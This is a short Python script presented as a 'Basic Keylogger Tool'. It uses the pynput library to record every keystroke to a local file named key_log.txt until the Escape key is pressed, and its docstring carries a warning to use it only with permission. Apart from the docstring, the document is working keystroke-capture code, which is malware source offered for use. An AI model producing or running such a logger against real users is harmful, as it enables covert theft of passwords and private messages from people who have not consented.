"""
Basic Keylogger Tool
--------------------
A Python script that logs and records all keystrokes to a file named 'key_log.txt'.

Warning: Use responsibly and only on devices where you have explicit permission.  
Misuse may be illegal and unethical.

Dependencies:
- pynput library for keyboard monitoring.
  Install using: pip install pynput

Usage:
Run the script, and it will record keys until you press the Escape key (Esc) to stop.
"""

from pynput.keyboard import Key, Listener

def on_press(key):
    with open("key_log.txt", "a") as log_file:
        try:
            log_file.write(str(key.char))
        except AttributeError:
            log_file.write('[' + str(key) + ']')

def on_release(key):
    if key == Key.esc:
        print("Escape pressed. Stopping keylogger.")
        return False

if __name__ == "__main__":
    print("Keylogger started. Press ESC to stop logging.")
    with Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
